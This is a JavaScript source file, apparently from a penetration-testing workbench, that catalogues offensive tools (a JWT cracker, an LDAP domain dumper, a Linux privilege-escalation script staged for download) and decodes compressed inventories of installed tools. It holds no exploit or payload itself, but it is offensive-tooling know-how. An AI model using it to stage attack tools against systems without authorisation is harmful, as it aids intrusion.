    "bins": [
      "jwt_tool.py",
      "jwt_tool"
    ],
    "canonical": "jwt_tool.py",
    "variants": [
      "jwt_tool.py",
      "jwt_tool"
    ],
    "source": "ticarpi/jwt_tool",
    "license": "GPL-3.0",
    "purpose": "CLI JWT tampering/cracking helper (pyjwt and OBOL Workbench JWT studio are already present).",
    "on_kali": false
  },
  {
    "key": "ldapdomaindump",
    "label": "ldapdomaindump",
    "category": "AD",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y python3-ldapdomaindump",
    "bins": [
      "ldapdomaindump"
    ],
    "canonical": "ldapdomaindump",
    "variants": [
      "ldapdomaindump"
    ],
    "source": "kali/python3-ldapdomaindump",
    "license": "MIT",
    "purpose": "HTML/JSON LDAP dumper used in PG AD writeups (ldapsearch, windapsearch, and bloodhound-python are already provisioned).",
    "on_kali": false
  },
  {
    "key": "lse.sh",
    "label": "lse.sh",
    "category": "Linux privesc",
    "os": "linux",
    "class": "stage-lin",
    "url": "https://github.com/diego-treitos/linux-smart-enumeration/releases/latest/download/lse.sh",
    "dest": "lse.sh",
    "bins": [
      "lse.sh"
    ],
    "canonical": "lse.sh",
    "variants": [
      "lse.sh"
    ],
    "source": "diego-treitos/linux-smart-enumeration",
    "license": "GPL-3.0",
    "purpose": "Present in download-arsenal.sh buildScript() yet missing canonical keys in OBOL.ARSENAL / OBOL.TOOL_STAGING.",
    "on_kali": false
  }
]).forEach(function (item) { A[item.key] = item; });
  if (A['obol-py312']) { A['jpype1'] = A['obol-py312']; A['jaydebeapi'] = A['obol-py312']; A['aerospike'] = A['obol-py312']; }

  Object.keys(A).forEach(function (k) {
    var e = A[k];
    var lk = k.toLowerCase();
    if (!A[lk]) A[lk] = e;
    if (e && typeof e === 'object') {
      var aliases = [].concat(e.variants || [], e.bins || [], e.dest ? [e.dest] : []);
      aliases.forEach(function (al) {
        var lal = String(al || '').toLowerCase();
        if (lal && !A[lal]) A[lal] = e;
        if (al && !A[al]) A[al] = e;
      });
    }
  });

  OBOL.ARSENAL = A;

  // Deterministic catalog metadata shared by buildScript() (Python v2 encoder) and _decodeArsenalBlock() (JS v2 decoder).
  // Entry tuple: [clsCode, defInv, extra]
  //   1 = system PATH (/usr/bin/<defInv>) [kali, apt]
  //   2 = user-local bin (~/.local/bin/<defInv>) [pipx, release-bin, shim]
  //   3 = staged payload (present:false, digests[k]='1', staged includes <extra>) [stage-win, stage-lin, material]
  //   4 = git clone (~/tools/<extra>/<defInv>, cloned[k]=~/tools/<extra>) [git]
  function _arsenalMeta(reg) {
    reg = reg || OBOL.ARSENAL || {};
    var meta = {}, seen = {};
    Object.keys(reg).sort().forEach(function (k) {
      var e = reg[k];
      if (!e || e.class === 'builtin' || seen[e.key]) return;
      seen[e.key] = 1;
      var vs = (e.variants && e.variants.length) ? e.variants : [e.canonical || e.key];
      var defInv = vs[0] || e.canonical || e.key;
      var cls = 1, extra = '';
      if (e.class === 'pipx' || e.class === 'release-bin' || e.class === 'shim') {
        cls = 2;
      } else if (e.class === 'stage-win' || e.class === 'stage-lin' || e.class === 'material') {
        cls = 3;
        extra = e.dest || e.key;
      } else if (e.class === 'git') {
        cls = 4;
        var gurl = ((e.install || '').match(/https?:\/\/[^\s"&|;]+/) || [''])[0];
        extra = gurl ? gurl.replace(/\.git$/, '').split('/').pop() : e.key;
      }
      meta[e.key] = [cls, defInv, extra];
    });
    return meta;
  }

  // Pure-JS RFC 1951 raw DEFLATE decompressor (handles stored, fixed-Huffman, and dynamic-Huffman blocks synchronously).
  function _inflateRaw(u8) {
    var LEN_BASE = [3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258];
    var LEN_EXTRA = [0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0];
    var DIST_BASE = [1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577];
    var DIST_EXTRA = [0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13];
    var CL_ORDER = [16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15];
    var pos = 0, bitBuf = 0, bitCnt = 0;
    function bits(n) {
      while (bitCnt < n) {
        if (pos >= u8.length) throw new Error('inflate EOF');
        bitBuf |= u8[pos++] << bitCnt;
        bitCnt += 8;
      }
      var v = bitBuf & ((1 << n) - 1);
      bitBuf >>>= n;
      bitCnt -= n;
      return v;
    }
    function buildTree(lengths) {
      var maxBits = 0, i;
      for (i = 0; i < lengths.length; i++) if (lengths[i] > maxBits) maxBits = lengths[i];
      var map = Object.create(null);
      if (maxBits === 0) return { map: map, max: 0 };
      var blCount = new Int32Array(maxBits + 1);
      for (i = 0; i < lengths.length; i++) if (lengths[i]) blCount[lengths[i]]++;
      var nextCode = new Int32Array(maxBits + 1), code = 0;
      for (var b = 1; b <= maxBits; b++) { code = (code + blCount[b - 1]) << 1; nextCode[b] = code; }
      for (i = 0; i < lengths.length; i++) {
        var l = lengths[i]; if (!l) continue;
        var c = nextCode[l]++, rev = 0;
        for (var j = 0; j < l; j++) rev = (rev << 1) | ((c >>> j) & 1);
        map[(l << 16) | rev] = i + 1;
      }
      return { map: map, max: maxBits };
    }
    function decodeSym(tree) {
      var cur = 0;
      for (var l = 1; l <= tree.max; l++) {
        while (bitCnt < 1) {
          if (pos >= u8.length) throw new Error('inflate EOF');
          bitBuf |= u8[pos++] << bitCnt;
          bitCnt += 8;
        }
        cur |= (bitBuf & 1) << (l - 1);
        bitBuf >>>= 1; bitCnt--;
        var sym = tree.map[(l << 16) | cur];
        if (sym) return sym - 1;
      }
      throw new Error('bad Huffman code');
    }
    var fixedLit = null, fixedDist = null;
    var out = new Uint8Array(Math.max(256, u8.length * 4)), outLen = 0;
    function pushByte(b) {
      if (outLen >= out.length) { var nx = new Uint8Array(out.length * 2); nx.set(out); out = nx; }
      out[outLen++] = b;
    }
    var bfinal = 0;
    while (!bfinal) {
      bfinal = bits(1);
      var btype = bits(2);
      if (btype === 0) {
        bitBuf = 0; bitCnt = 0;
        if (pos + 4 > u8.length) throw new Error('stored header EOF');
        var len = u8[pos] | (u8[pos + 1] << 8), nlen = u8[pos + 2] | (u8[pos + 3] << 8);
        pos += 4;
        if ((len ^ 0xffff) !== nlen || pos + len > u8.length) throw new Error('stored block corrupt');
        while (outLen + len > out.length) { var nx2 = new Uint8Array(out.length * 2); nx2.set(out); out = nx2; }
        out.set(u8.subarray(pos, pos + len), outLen);
        outLen += len; pos += len;
      } else if (btype === 1 || btype === 2) {
        var litTree, distTree;
        if (btype === 1) {
          if (!fixedLit) {
            var fl = new Uint8Array(288), fd = new Uint8Array(32), k;
            for (k = 0; k <= 143; k++) fl[k] = 8;
            for (k = 144; k <= 255; k++) fl[k] = 9;
            for (k = 256; k <= 279; k++) fl[k] = 7;
            for (k = 280; k <= 287; k++) fl[k] = 8;
            for (k = 0; k < 32; k++) fd[k] = 5;
            fixedLit = buildTree(fl); fixedDist = buildTree(fd);
          }
          litTree = fixedLit; distTree = fixedDist;
        } else {
          var hlit = bits(5) + 257, hdist = bits(5) + 1, hclen = bits(4) + 4;
          var clLens = new Uint8Array(19);
          for (var ci = 0; ci < hclen; ci++) clLens[CL_ORDER[ci]] = bits(3);
          var clTree = buildTree(clLens), allLens = new Uint8Array(hlit + hdist), idx = 0;
          while (idx < hlit + hdist) {
            var s = decodeSym(clTree);
            if (s < 16) allLens[idx++] = s;
            else if (s === 16) { var r1 = bits(2) + 3, pv = allLens[idx - 1]; while (r1-- > 0) allLens[idx++] = pv; }
            else if (s === 17) { var z1 = bits(3) + 3; while (z1-- > 0) allLens[idx++] = 0; }
            else { var z2 = bits(7) + 11; while (z2-- > 0) allLens[idx++] = 0; }
          }
          litTree = buildTree(allLens.subarray(0, hlit));
          distTree = buildTree(allLens.subarray(hlit));
        }
        for (;;) {
          var sym = decodeSym(litTree);
          if (sym === 256) break;
          if (sym < 256) pushByte(sym);
          else {
            var li = sym - 257, copyLen = LEN_BASE[li] + (LEN_EXTRA[li] ? bits(LEN_EXTRA[li]) : 0);
            var di = decodeSym(distTree), copyDist = DIST_BASE[di] + (DIST_EXTRA[di] ? bits(DIST_EXTRA[di]) : 0);
            if (copyDist > outLen) throw new Error('bad LZ77 distance');
            for (var cpi = 0; cpi < copyLen; cpi++) pushByte(out[outLen - copyDist]);
          }
        }
      } else {
        throw new Error('invalid BTYPE');
      }
    }
    return out.subarray(0, outLen);
  }

  function _b64ToBytes(b64) {
    if (typeof Uint8Array !== 'undefined' && typeof Uint8Array.fromBase64 === 'function') {
      return Uint8Array.fromBase64(b64);
    }
    if (typeof atob === 'function') {
      var bin = atob(b64), arr = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
      return arr;
    }
    if (typeof Buffer !== 'undefined') return new Uint8Array(Buffer.from(b64, 'base64'));
    throw new Error('no base64 decoder');
  }

  function _bytesToUtf8(u8) {
    if (typeof TextDecoder !== 'undefined') return new TextDecoder('utf-8').decode(u8);
    if (typeof Buffer !== 'undefined') return Buffer.from(u8).toString('utf8');
    var s = '';
    for (var i = 0; i < u8.length; i++) s += String.fromCharCode(u8[i]);
    return decodeURIComponent(escape(s));
  }

  function _expandV2Payload(p) {
    if (!p || typeof p !== 'object' || p.v !== 2) return null;
    var sep = (p.h && p.h.indexOf('\\') >= 0 && p.h.indexOf('/') < 0) ? '\\' : '/';
    function joinP() {
      var out = arguments[0] || '';
      for (var i = 1; i < arguments.length; i++) {
        var seg = arguments[i]; if (!seg) continue;
        out = out.replace(/[\/\\]+$/, '') + sep + String(seg).replace(/^[\/\\]+/, '');
      }
      return out;
    }
    var home = p.h || '/home/kali';
    function expandHome(s) {
      if (!s || typeof s !== 'string') return s || '';
      if (s === '~') return home;
      if (s.indexOf('~/') === 0 || s.indexOf('~\\') === 0) return home + s.slice(1);
      return s;
    }
    var localBin = joinP(home, '.local', 'bin');
    var cachedir = p.c ? expandHome(p.c) : joinP(home, '.obol', 'arsenal');
    var tooldir = p.t ? expandHome(p.t) : joinP(home, 'tools');
    var wwwdir = p.w ? expandHome(p.w) : joinP(cachedir, 'www');
    var macros = [
      ['@l', localBin], ['@w', wwwdir], ['@c', cachedir], ['@t', tooldir], ['~', home],
      ['@ul', '/usr/local/bin'], ['@sb', '/usr/sbin'], ['@b', '/usr/bin'],
      ['@wl', '/usr/share/wordlists'], ['@sh', '/usr/share']
    ];
    function expand(s) {
      if (!s || typeof s !== 'string') return s || '';
      if (s.indexOf('python3 ') === 0) return 'python3 ' + expand(s.slice(8));
      for (var i = 0; i < macros.length; i++) {
        var tk = macros[i][0], val = macros[i][1];
        if (s === tk) return val;
        if (s.indexOf(tk + '/') === 0 || s.indexOf(tk + '\\') === 0) return val + s.slice(tk.length);
      }
      return s;
    }

    var meta = _arsenalMeta(OBOL.ARSENAL);
    var ov = p.o || {};
    var am = p.am ? 1 : 0;
    var setList = am ? (p.pr || []) : (p.ab || []);
    var setMap = Object.create(null);
    for (var si = 0; si < setList.length; si++) setMap[setList[si]] = 1;

    var tools = {}, digests = {}, cloned = {}, expStaged = [];
    Object.keys(meta).forEach(function (k) {
      var m = meta[k], cls = m[0], defInv = m[1], extra = m[2];
      if (Object.prototype.hasOwnProperty.call(ov, k)) {
        var rec = ov[k] || {};
        var rt = rec.t;
        if (!rt) {
          tools[k] = { present: false };
        } else {
          var tObj = {
            present: true,
            invocation: expand(rt[0] || defInv),
            path: expand(rt[1] || '')
          };
          if (rt[2]) tObj.via = rt[2];
          if (rt[3]) tObj.dir = expand(rt[3]);
          if (rt[4] && typeof rt[4] === 'object') {
            var sc = {};
            Object.keys(rt[4]).forEach(function (sk) { sc[sk] = expand(rt[4][sk]); });
            tObj.scripts = sc;
          }
          tools[k] = tObj;
        }
        if (rec.dg) digests[k] = '1';
        if (rec.cl) cloned[k] = expand(rec.cl);
        if (cls === 3 && rec.dg && extra && expStaged.indexOf(extra) < 0) expStaged.push(extra);
        return;
      }
      var isActive = am ? !!setMap[k] : !setMap[k];
      if (!isActive) {
        tools[k] = { present: false };
        return;
      }
      if (cls === 1) {
        tools[k] = { present: true, invocation: defInv, path: '/usr/bin/' + defInv };
      } else if (cls === 2) {
        tools[k] = { present: true, invocation: defInv, path: joinP(localBin, defInv) };
      } else if (cls === 3) {
        tools[k] = { present: false };
        digests[k] = '1';
        if (extra && expStaged.indexOf(extra) < 0) expStaged.push(extra);
      } else if (cls === 4) {
        var d = joinP(tooldir, extra), fp = joinP(d, defInv);
        var inv = /\.py$/i.test(fp) ? ('python3 ' + fp) : fp;
        var scMap = {}; scMap[defInv.toLowerCase()] = fp;
        tools[k] = { present: true, invocation: inv, path: fp, dir: d, scripts: scMap, via: 'cloned' };
        cloned[k] = d;
      }
    });

    var srMap = Object.create(null);
    (p.sr || []).forEach(function (f) { srMap[f] = 1; });
    var staged = expStaged.filter(function (f) { return !srMap[f]; });
    (p.sx || []).forEach(function (f) { if (staged.indexOf(f) < 0) staged.push(f); });

    var wl = {};
    Object.keys(p.wl || {}).forEach(function (wk) { wl[wk] = expand(p.wl[wk]); });

    var missing = {};
    if (p.m && typeof p.m === 'object' && !Array.isArray(p.m)) {
      missing = p.m;
    } else {
      var regM = OBOL.ARSENAL || {}, seenM = Object.create(null), stagedSet = Object.create(null);
      for (var sti = 0; sti < staged.length; sti++) stagedSet[staged[sti]] = 1;
      Object.keys(regM).forEach(function (rk) {
        var e = regM[rk];
        if (!e || seenM[e.key] || e.class === 'kali' || e.class === 'builtin' || e.manual) return;
        seenM[e.key] = 1;
        var sat = (tools[e.key] && tools[e.key].present) || !!digests[e.key] || !!cloned[e.key] || !!(e.dest && stagedSet[e.dest]);
        if (!sat) {
          missing[e.key] = e.manual_url || e.url || (e.gh_repo ? 'https://github.com/' + e.gh_repo : '') || e.install || '';
        }
      });
    }

    return {
      v: 2,
      tools: tools,
      staged: staged,
      wwwdir: wwwdir,
      tooldir: tooldir,
      cachedir: cachedir,
      lhost: p.ip || '',
      lhost_iface: p.if || '',
      digests: digests,
      cloned: cloned,
      wordlists: wl,
      missing: missing,
      proxychains_tor_default: !!p.pc,
      proxychains_conf: expand(p.pcf || '')
    };
  }

  // Decode either an OBOL-ARSENAL v2 (deflate+base64) or OBOL-ARSENAL v1 (raw JSON) paste block.
  function _decodeArsenalBlock(text) {
    if (!text) return null;
    var clean = String(text).replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, '');
    // 1. Check for OBOL-ARSENAL v2 (or v1 header followed by base64 lines in mixed callers)
    var m2 = /OBOL-ARSENAL(?:\s+v[12])?[ \t]*\r?\n([\s\S]*)/i.exec(clean);
    if (m2) {
      var lines = m2[1].split(/\r?\n/), b64Parts = [];
      for (var li = 0; li < lines.length; li++) {
        var ln = lines[li].trim();
        if (!ln) { if (b64Parts.length) break; else continue; }
        if (/^(?:END-OBOL-ARSENAL|\u2702|---|===|[$#>]|\[\d{4}-|[┌╭└╰])/.test(ln)) break;
        if (/^[A-Za-z0-9+/=]+$/.test(ln)) b64Parts.push(ln);
        else break;
      }
      if (b64Parts.length) {
        try {
          var rawBytes = _inflateRaw(_b64ToBytes(b64Parts.join('')));
          var parsed2 = JSON.parse(_bytesToUtf8(rawBytes));
          var expanded = _expandV2Payload(parsed2);
          if (expanded && expanded.tools) return expanded;
        } catch (e) {}
      }
    }
    // 2. Fallback: OBOL-ARSENAL v1 (or bare JSON object with .tools)
    var i = clean.indexOf('OBOL-ARSENAL');
    var scan = i >= 0 ? clean.slice(i) : clean;
    var start = scan.indexOf('{');
    if (start < 0) return null;
    var depth = 0, inStr = false, esc = false, end = -1;
    for (var p = start; p < scan.length; p++) {
      var c = scan[p];
      if (inStr) { if (esc) esc = false; else if (c === '\\') esc = true; else if (c === '"') inStr = false; continue; }
      if (c === '"') inStr = true;
      else if (c === '{') depth++;
      else if (c === '}') { depth--; if (depth === 0) { end = p + 1; break; } }
    }
    if (end < 0) return null;
    try {
      var obj = JSON.parse(scan.slice(start, end));
      if (obj && typeof obj === 'object' && obj.tools) return obj;
    } catch (e) {}
    return null;
  }

  function _arsenalSummary(prof, reg) {
    reg = reg || OBOL.ARSENAL || {};
    var seen = Object.create(null);
    var total = 0, ready = 0, manualTotal = 0, manualMissing = 0, builtinTotal = 0;
    var tools = (prof && prof.tools) || {};
    var staged = (prof && prof.staged) || [];
    var digests = (prof && prof.digests) || {};
    var cloned = (prof && prof.cloned) || {};
    Object.keys(reg).forEach(function (k) {
      var e = reg[k];
      if (!e || seen[e.key]) return;
      seen[e.key] = 1;
      var pres = e.class === 'builtin' || !!(prof && ((tools[e.key] && tools[e.key].present)
        || staged.indexOf(e.dest || '') >= 0 || !!digests[e.key] || !!cloned[e.key]));
      if (e.manual) {
        manualTotal++;
        if (prof && !pres) manualMissing++;
        return;
      }
      total++;
      if (e.class === 'builtin') builtinTotal++;
      if (prof && pres) ready++;
    });
    return { total: total, ready: ready, manualTotal: manualTotal, manualMissing: manualMissing, builtinTotal: builtinTotal };
  }

  OBOL._arsenalMeta = _arsenalMeta;
  OBOL._arsenalSummary = _arsenalSummary;
  OBOL._inflateRaw = _inflateRaw;
  OBOL._decodeArsenalBlock = _decodeArsenalBlock;
})(typeof globalThis !== 'undefined' ? globalThis : this);
